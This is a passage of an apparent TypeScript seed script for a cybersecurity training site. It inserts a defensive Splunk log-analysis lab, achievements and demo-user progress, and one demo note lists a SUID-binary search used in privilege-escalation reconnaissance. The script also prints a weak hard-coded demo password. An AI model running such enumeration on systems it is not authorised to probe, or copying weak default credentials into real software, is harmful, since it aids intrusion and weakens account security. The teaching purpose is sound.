      courseId: insertedCourses[6].id,
      title: "Lab: SIEM Log Analysis with Splunk",
      slug: "siem-log-analysis",
      description:
        "Set up Splunk, ingest security logs, create dashboards, and investigate a simulated security incident using real-world log data.",
      instructions: `# SIEM Log Analysis Lab

## Setup
1. Download Splunk Free from splunk.com
2. Install and start the service
3. Access web interface at http://localhost:8000

## Part 1: Log Ingestion
1. Add data sources: /var/log/auth.log, /var/log/syslog
2. Configure source types correctly
3. Verify data is being indexed

## Part 2: Basic Searches
\`\`\`spl
# Find failed login attempts
index=main sourcetype=auth "Failed password"

# Count events by source IP
index=main | stats count by src_ip | sort -count

# Timeline of events
index=main | timechart count by sourcetype
\`\`\`

## Part 3: Incident Investigation
A simulated breach has occurred. Use Splunk to investigate:
1. When did the first suspicious activity occur?
2. What was the attack vector?
3. Which systems were compromised?
4. What data was accessed or exfiltrated?

## Part 4: Dashboard Creation
Create a security dashboard with:
- Failed login attempts over time
- Top source IPs
- Alert rules for suspicious patterns
- Geographic visualization of attacks

## Deliverable
Write an incident report based on your investigation.`,
      labType: "guided" as const,
      difficulty: "intermediate" as const,
      xpReward: 90,
      estimatedMinutes: 90,
      hints: [
        "Use 'stats count by' for aggregation queries",
        "The timechart command is great for visualizing trends",
        "Look for patterns: repeated failures, unusual hours, rare source IPs",
      ],
      objectives: [
        "Install and configure Splunk",
        "Ingest and parse security logs",
        "Perform search queries and create reports",
        "Investigate a simulated security incident",
        "Build a security monitoring dashboard",
      ],
      tools: ["Splunk Free", "Log files", "Kali Linux"],
      order: 1,
    },
  ];

  await db.insert(schema.labs).values(labsData);

  // Create achievements
  await db.insert(schema.achievements).values([
    {
      title: "First Steps",
      description: "Complete your first lesson",
      icon: "🎯",
      xpReward: 50,
      criteria: "complete_first_lesson",
    },
    {
      title: "Lab Rat",
      description: "Complete your first hands-on lab",
      icon: "🔬",
      xpReward: 100,
      criteria: "complete_first_lab",
    },
    {
      title: "Week Warrior",
      description: "Maintain a 7-day learning streak",
      icon: "🔥",
      xpReward: 200,
      criteria: "streak_7_days",
    },
    {
      title: "Shell Shocked",
      description: "Complete all Linux command line challenges",
      icon: "💻",
      xpReward: 300,
      criteria: "complete_linux_labs",
    },
    {
      title: "Bug Hunter",
      description: "Find your first web vulnerability in a lab",
      icon: "🐛",
      xpReward: 150,
      criteria: "complete_web_vuln_lab",
    },
    {
      title: "Crypto Wizard",
      description: "Complete all cryptography labs",
      icon: "🧙",
      xpReward: 250,
      criteria: "complete_crypto_labs",
    },
    {
      title: "Network Ninja",
      description: "Analyze 10 packet captures",
      icon: "🥷",
      xpReward: 200,
      criteria: "analyze_10_pcaps",
    },
    {
      title: "Script Kiddie No More",
      description: "Write your first security tool in Python",
      icon: "🐍",
      xpReward: 175,
      criteria: "complete_python_tool",
    },
    {
      title: "Course Completionist",
      description: "Complete an entire course",
      icon: "🏆",
      xpReward: 500,
      criteria: "complete_full_course",
    },
    {
      title: "Capture The Flag",
      description: "Successfully submit a CTF flag",
      icon: "🚩",
      xpReward: 150,
      criteria: "submit_ctf_flag",
    },
  ]);

  // Add some progress for demo user
  const allLabs = await db.select().from(schema.labs);
  if (demoUser && allLabs.length > 0) {
    await db.insert(schema.userProgress).values([
      {
        userId: demoUser.id,
        courseId: course1.id,
        lessonId: null,
        labId: allLabs[0].id,
        completed: true,
        score: 95,
        timeSpent: 55,
        completedAt: new Date("2024-12-01"),
      },
      {
        userId: demoUser.id,
        courseId: course1.id,
        lessonId: null,
        labId: allLabs[1].id,
        completed: true,
        score: 88,
        timeSpent: 85,
        completedAt: new Date("2024-12-03"),
      },
      {
        userId: demoUser.id,
        courseId: insertedCourses[1].id,
        lessonId: null,
        labId: allLabs[2].id,
        completed: true,
        score: 92,
        timeSpent: 40,
        completedAt: new Date("2024-12-05"),
      },
      {
        userId: demoUser.id,
        courseId: insertedCourses[2].id,
        lessonId: null,
        labId: allLabs[3].id,
        completed: false,
        score: null,
        timeSpent: 20,
      },
    ]);

    await db.insert(schema.labSubmissions).values([
      {
        userId: demoUser.id,
        labId: allLabs[0].id,
        answer: "Lab completed successfully",
        correct: true,
        xpAwarded: 75,
      },
      {
        userId: demoUser.id,
        labId: allLabs[1].id,
        answer: "Analysis report submitted",
        correct: true,
        xpAwarded: 100,
      },
    ]);

    await db.insert(schema.bookmarks).values([
      { userId: demoUser.id, courseId: insertedCourses[3].id },
      { userId: demoUser.id, labId: allLabs[4].id },
    ]);

    await db.insert(schema.notes).values([
      {
        userId: demoUser.id,
        courseId: course1.id,
        title: "CIA Triad Key Points",
        content:
          "Confidentiality - prevent unauthorized access\nIntegrity - prevent unauthorized modification\nAvailability - ensure authorized access when needed\n\nRemember: Security is about balance between all three!",
      },
      {
        userId: demoUser.id,
        labId: allLabs[2].id,
        title: "Useful Linux Commands",
        content:
          "find / -perm -u=s 2>/dev/null — find SUID binaries\nnetstat -tulnp — show listening ports\nps aux — show all processes\ngrep -r 'pattern' /path — recursive search",
      },
    ]);
  }

  console.log("✅ Seeding complete!");
  console.log(`   → ${insertedCourses.length} courses`);
  console.log(`   → ${labsData.length} labs`);
  console.log(`   → 3 users (demo@cyberguard.io / password123)`);
  console.log(`   → 10 achievements`);

  await pool.end();
}

seed().catch(console.error);
